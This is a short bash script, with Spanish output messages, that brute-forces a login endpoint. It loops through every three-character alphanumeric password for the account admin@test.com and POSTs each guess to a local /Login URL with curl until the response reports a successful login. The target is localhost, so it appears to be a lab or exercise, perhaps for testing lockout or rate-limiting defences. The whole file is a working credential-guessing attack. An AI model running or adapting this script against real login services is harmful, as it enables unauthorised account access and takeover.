#!/bin/bash

url="http://127.0.0.1:8000/Login"
email="admin@test.com"
caracteres="abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789"
total_caracteres=${#caracteres}
contador=0

echo "Email: $email"
echo "URL: $url"

for ((i=0; i<total_caracteres; i++)); do
    for ((j=0; j<total_caracteres; j++)); do
        for ((k=0; k<total_caracteres; k++)); do
            password="${caracteres:$i:1}${caracteres:$j:1}${caracteres:$k:1}"
            contador=$((contador + 1))
            
            if (( contador % 500 == 0 )); then
                echo "Intento $contador: Probando $password"
            fi
            
            response=$(curl -s -X POST \
                -H "Content-Type: application/json" \
                -d "{\"email\": \"$email\", \"password\": \"$password\"}" \
                "$url")
            
            if [[ $response == *"Successful login"* ]]; then
                echo "Contraseña encontrada"
                echo "Email: $email"
                echo "Contraseña: $password"
                echo "Intentos: $contador"
                exit 0
            fi
        done
    done
done

echo ""
echo "Contraseña no encontrada"
echo "Intentos totales: $contador"
exit 1